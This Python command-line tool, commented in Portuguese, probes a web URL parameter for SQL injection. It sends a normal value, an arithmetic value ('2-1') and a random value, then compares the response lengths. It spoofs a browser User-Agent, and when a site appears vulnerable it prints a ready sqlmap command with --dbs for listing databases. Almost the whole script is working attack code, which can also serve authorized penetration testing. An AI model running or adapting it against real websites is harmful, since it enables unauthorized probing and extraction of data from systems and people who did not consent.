import requests
import argparse
from colorama import Fore, Style, init
import time

# Inicializa cores e limpa no final
init(autoreset=True)

def test_math_injection(url, inj_param, normal_val, math_val, extra_params):
    print(f"{Fore.CYAN}[*] Alvo Base: {Style.BRIGHT}{url}")
    print(f"{Fore.CYAN}[*] Injetando em: {Style.BRIGHT}{inj_param}")
    
    # Cabeçalhos para parecer um navegador
    headers = {
        'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.0.0 Safari/537.36'
    }

    # Prepara os parâmetros extras (ex: language=cn)
    # Transforma string "key=val&key2=val2" em dicionário
    base_payload = {}
    if extra_params:
        for pair in extra_params.split('&'):
            if '=' in pair:
                key, value = pair.split('=')
                base_payload[key] = value

    # Função auxiliar para fazer o request
    def send_request(val_to_test, description):
        # Copia o payload base e atualiza o parâmetro de teste
        payload = base_payload.copy()
        payload[inj_param] = val_to_test
        
        print(f"{Fore.BLUE}    -> Testando {description}: {inj_param}={val_to_test}")
        try:
            r = requests.get(url, params=payload, headers=headers, timeout=10)
            return len(r.text), r.status_code
        except Exception as e:
            print(f"{Fore.RED}[!] Erro: {e}")
            return 0, 0

    print(f"\n{Fore.YELLOW}[*] Iniciando testes...")

    # 1. Request Normal
    len_normal, code_normal = send_request(normal_val, "NORMAL")
    time.sleep(1)

    # 2. Request Math
    len_math, code_math = send_request(math_val, "MATEMÁTICA")
    time.sleep(1)

    # 3. Request Erro (Valor aleatório grande)
    len_error, code_error = send_request("998877", "ERRO/ALEATÓRIO")

    # Análise dos Resultados
    print(f"\n{Fore.WHITE}--- ANÁLISE ---")
    print(f"Normal: {len_normal} bytes (Status {code_normal})")
    print(f"Math:   {len_math} bytes (Status {code_math})")
    print(f"Erro:   {len_error} bytes (Status {code_error})")

    # Lógica de Detecção
    diff_math = abs(len_normal - len_math)
    diff_error = abs(len_normal - len_error)

    # Se a resposta Matemática for IGUAL a Normal (diferença pequena)
    # E a resposta de Erro for DIFERENTE da Normal (diferença grande)
    if diff_math < 50 and diff_error > 50:
        print(f"\n{Fore.GREEN}{Style.BRIGHT}[+] VULNERABILIDADE CONFIRMADA (SQL Injection Lógico)!")
        print(f"{Fore.GREEN}O servidor resolveu '{math_val}' para '{normal_val}'.")
        print(f"Comando sugerido para SQLMap:")
        print(f"{Fore.LIGHTBLACK_EX}sqlmap -u \"{url}?{inj_param}={normal_val}&{extra_params}\" -p {inj_param} --dbs")
    
    elif diff_math < 50 and diff_error < 50:
        print(f"\n{Fore.RED}[-] Provável Falso Positivo.")
        print("O servidor retorna o mesmo conteúdo independentemente do valor inserido.")
    
    else:
        print(f"\n{Fore.YELLOW}[?] Comportamento inconclusivo.")
        print("A injeção matemática gerou uma resposta diferente da original.")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Tool de Validação SQLi Matemático")
    
    parser.add_argument("-u", "--url", required=True, help="URL base (sem query string)")
    parser.add_argument("-p", "--param", required=True, help="Parâmetro vulnerável (ex: first_level_type)")
    parser.add_argument("-e", "--extra", required=False, help="Outros parâmetros necessários (ex: language=cn&second_level_type=1)")
    
    args = parser.parse_args()
    
    test_math_injection(args.url, args.param, "1", "2-1", args.extra)
